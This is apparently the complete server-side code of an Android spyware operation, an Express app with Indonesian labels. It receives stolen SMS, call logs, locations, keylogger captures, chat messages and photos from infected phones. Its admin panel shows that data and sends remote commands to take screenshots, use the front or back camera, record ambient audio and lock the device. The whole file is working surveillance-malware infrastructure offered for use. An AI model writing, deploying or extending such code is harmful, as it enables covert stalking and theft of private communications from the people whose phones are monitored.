const express = require('express');
const { Pool } = require('pg');
const multer = require('multer');
const crypto = require('crypto');

const app = express();
const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: { rejectUnauthorized: false }
});
const ADMIN = process.env.ADMIN_KEY || 'ganti-kunci-ini';
const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 15 * 1024 * 1024 }
});

app.use(express.json({ limit: '2mb' }));
const q = (t, p) => pool.query(t, p);

async function devAuth(req, res, next) {
  try {
    const dev = req.header('X-Device-Id') || '';
    const tok = (req.header('Authorization') || '').replace('Bearer ', '');
    const r = await q('SELECT id FROM devices WHERE device_id=$1 AND token=$2', [dev, tok]);
    if (!r.rowCount) return res.status(401).json({ ok: false });
    req.dev = r.rows[0].id;
    await q('UPDATE devices SET last_seen=now() WHERE id=$1', [req.dev]);
    next();
  } catch (e) { res.status(500).json({ ok: false }); }
}

app.post('/v1/register', async (req, res) => {
  const { email, device_id, model, brand } = req.body;
  if (!device_id) return res.status(400).json({ ok: false });
  const token = crypto.randomBytes(24).toString('hex');
  await q(`INSERT INTO devices (device_id, token, email, model, brand)
           VALUES ($1,$2,$3,$4,$5)
           ON CONFLICT (device_id) DO UPDATE
           SET token=EXCLUDED.token, email=EXCLUDED.email, model=EXCLUDED.model`,
          [device_id, token, email, model, brand]);
  res.json({ ok: true, token });
});

app.post('/v1/ingest/sms', devAuth, async (req, res) => {
  const { address, body, dir, ts } = req.body;
  await q('INSERT INTO sms (device,address,body,dir,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, address, body, dir, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/call', devAuth, async (req, res) => {
  const { number, type, duration, ts } = req.body;
  await q('INSERT INTO calls (device,number,type,duration,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, number, type, duration, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/location', devAuth, async (req, res) => {
  const { lat, lng, acc, ts } = req.body;
  await q('INSERT INTO locations (device,lat,lng,acc,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, lat, lng, acc, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/keylog', devAuth, async (req, res) => {
  const { app: a, pkg, text, ts } = req.body;
  await q('INSERT INTO keylogs (device,app,pkg,text,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, a, pkg, text, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/chat', devAuth, async (req, res) => {
  const { app: a, from, text, ts } = req.body;
  await q('INSERT INTO chats (device,app,sender,text,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, a, from, text, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/heartbeat', devAuth, async (req, res) => {
  const { battery, charging } = req.body;
  await q('UPDATE devices SET battery=$2, charging=$3, last_seen=now() WHERE id=$1',
    [req.dev, battery, charging]);
  res.json({ ok: true });
});

app.post('/v1/ingest/file', devAuth, upload.single('file'), async (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false });
  await q('INSERT INTO files (device,kind,name,mime,data) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, req.body.kind || 'file', req.file.originalname, req.file.mimetype, req.file.buffer]);
  res.json({ ok: true });
});

app.post('/v1/ingest/camera_status', devAuth, (req, res) => res.json({ ok: true }));
app.post('/v1/commands/ack', devAuth, (req, res) => res.json({ ok: true }));

app.get('/v1/commands', devAuth, async (req, res) => {
  const r = await q('SELECT id, code FROM commands WHERE device=$1 AND sent_at IS NULL ORDER BY id LIMIT 10', [req.dev]);
  for (const row of r.rows) await q('UPDATE commands SET sent_at=now() WHERE id=$1', [row.id]);
  res.json({ commands: r.rows.map(x => ({ code: x.code })) });
});

app.get('/files/:id', async (req, res) => {
  const r = await q('SELECT mime, data FROM files WHERE id=$1', [req.params.id]);
  if (!r.rowCount) return res.status(404).end();
  res.set('Content-Type', r.rows[0].mime || 'application/octet-stream');
  res.set('Cache-Control', 'public, max-age=86400');
  res.send(r.rows[0].data);
});

app.get('/', (req, res) => res.redirect('/panel?key=' + (req.query.key || '')));

app.get('/panel', async (req, res) => {
  if (req.query.key !== ADMIN) return res.status(401).send('<h3>Kunci salah</h3>');
  const devs = await q('SELECT * FROM devices ORDER BY last_seen DESC LIMIT 20');
  const d = devs.rows[0];
  if (!d) return res.send('<h3>Belum ada perangkat</h3>');
  const [sms, calls, locs, keys, files] = await Promise.all([
    q('SELECT * FROM sms WHERE device=$1 ORDER BY id DESC LIMIT 40', [d.id]),
    q('SELECT * FROM calls WHERE device=$1 ORDER BY id DESC LIMIT 40', [d.id]),
    q('SELECT * FROM locations WHERE device=$1 ORDER BY id DESC LIMIT 20', [d.id]),
    q('SELECT * FROM keylogs WHERE device=$1 ORDER BY id DESC LIMIT 40', [d.id]),
    q('SELECT id FROM files WHERE device=$1 ORDER BY id DESC LIMIT 12', [d.id])
  ]);
  const esc = s => String(s ?? '').replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
  const when = t => new Date(Number(t)).toLocaleString('id-ID');

  res.send(`<!doctype html><meta name=viewport content="width=device-width,initial-scale=1">
<style>body{font:14px system-ui;margin:0;padding:12px;background:#0f1420;color:#e6eaf0}
h2{font-size:15px;margin:18px 0 6px;color:#8fb4ff}table{width:100%;border-collapse:collapse;font-size:12px}
td{border-bottom:1px solid #26303f;padding:5px 3px;vertical-align:top}.m{color:#8fa0b6}
img{width:72px;height:72px;object-fit:cover;border-radius:6px;margin:2px}
a{color:#8fb4ff}button{font:inherit;padding:6px 10px;margin:2px;border-radius:6px;border:1px solid #2b7cff;background:#2b7cff22;color:#cfe0ff}</style>
<h2>Perangkat</h2>
${devs.rows.map(x => `<div class=m>${esc(x.model)} · ${esc(x.device_id)} · baterai ${x.battery}% · ${new Date(x.last_seen).toLocaleString('id-ID')}</div>`).join('')}
<h2>Perintah</h2>
${['SCREENSHOT', 'CAMERA_FRONT', 'CAMERA_BACK', 'LOCATE', 'AMBIENT_30', 'LOCK']
    .map(c => `<button onclick="cmd('${c}')">${c}</button>`).join('')}
<h2>Foto & screenshot</h2>
${files.rows.map(f => `<a href="/files/${f.id}" target=_blank><img src="/files/${f.id}"></a>`).join('') || '<div class=m>belum ada</div>'}
<h2>SMS</h2><table>${sms.rows.map(s => `<tr><td class=m>${esc(s.address)}<br>${when(s.ts)}</td><td>${esc(s.body)}</td></tr>`).join('')}</table>
<h2>Panggilan</h2><table>${calls.rows.map(c => `<tr><td class=m>${esc(c.number)}</td><td>${c.type} · ${c.duration}s</td><td class=m>${when(c.ts)}</td></tr>`).join('')}</table>
<h2>Lokasi</h2><table>${locs.rows.map(l => `<tr><td class=m>${when(l.ts)}</td><td><a href="https://maps.google.com/?q=${l.lat},${l.lng}" target=_blank>${l.lat.toFixed(5)}, ${l.lng.toFixed(5)}</a></td></tr>`).join('')}</table>
<h2>Keylogger</h2><table>${keys.rows.map(k => `<tr><td class=m>${esc(k.app)}</td><td>${esc(k.text)}</td></tr>`).join('')}</table>
<script>
async function cmd(c){await fetch('/panel/cmd?key=${ADMIN}&device=${d.id}&code='+c,{method:'POST'});alert('Dikirim: '+c)}
</script>`);
});

app.post('/panel/cmd', async (req, res) => {
  if (req.query.key !== ADMIN) return res.status(401).end();
  await q('INSERT INTO commands (device,code) VALUES ($1,$2)', [req.query.device, req.query.code]);
  res.json({ ok: true });
});

const port = process.env.PORT || 3000;
app.listen(port, () => console.log('jalan di ' + port));
